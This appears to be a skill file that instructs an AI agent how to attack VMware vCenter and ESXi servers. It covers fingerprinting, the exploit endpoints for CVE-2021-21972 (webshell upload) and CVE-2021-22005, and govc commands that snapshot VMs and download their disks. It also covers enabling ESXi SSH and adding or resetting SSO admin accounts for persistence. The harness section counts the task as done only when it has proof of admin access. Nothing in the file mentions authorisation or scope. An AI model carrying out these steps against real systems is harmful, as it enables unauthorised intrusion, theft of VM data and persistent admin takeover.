---
name: vmware-vcenter
description: vCenter/ESXi: CVE chain, SSO, API, snapshots, shell
---

# VMware vCenter and ESXi

## Fingerprint

- `curl -sk https://<host>/ui/` shows the vSphere version; `/sdk` is the
  SOAP endpoint; `/rest/com/vmware/cis/session` answers on vCenter.
- ESXi: `https://<host>/ui`, `/sdk`, `/host`; `nmap -p 443,902,5480`.

## Pre-auth paths

- CVE-2021-21972 (vCenter upload): POST to
  `/ui/vropspluginui/rest/services/uploadova` with a file writes into a
  web-served directory -> webshell.
- CVE-2021-22005 (analytics upload): POST to
  `/analytics/telemetry/ph/api/hyper/send?_c=&_i=` -> arbitrary write.
- CVE-2022-22954 (vROPS SSTI), CVE-2022-22960 (priv esc).

## With credentials

- `export GOVC_URL=https://host GOVC_USERNAME=u GOVC_PASSWORD=p
  GOVC_INSECURE=1`; then `govc ls /`, `govc find -type m`,
  `govc object.collect`.
- REST: `curl -sk -X POST https://host/rest/com/vmware/cis/session -u
  user:pass` -> `vmware-api-session-id`.
- Snapshot abuse: `govc snapshot.create -vm <vm> pwn` then
  `govc datastore.download` the vmdk and mount it to read the disk.
- ESXi shell: enable SSH via the Host Client, then `vim-cmd` commands.

## Post-exploit

- vCenter SSO: `vmafd-cli` / `sso-config` from the appliance console can
  reset or add an SSO admin.
- Create a new admin user and grant the role; verify with `govc`.

## Output

Version, the path used, proof of admin access, and one command showing it.

## Harness

- Load with `skill_view`; the prompt lists only name and description.
- Tools this skill names: `shell`, `read`, `write`.
- Data from the network taints the session (fetch, web_search, web_extract,
  browser): exec calls ask for approval afterwards, even in auto.
- Writes inside the workspace run directly; writes outside it and to engine-
  owned files ask first.
- Done means the Output section above is filled from real command output, not
  summarised.
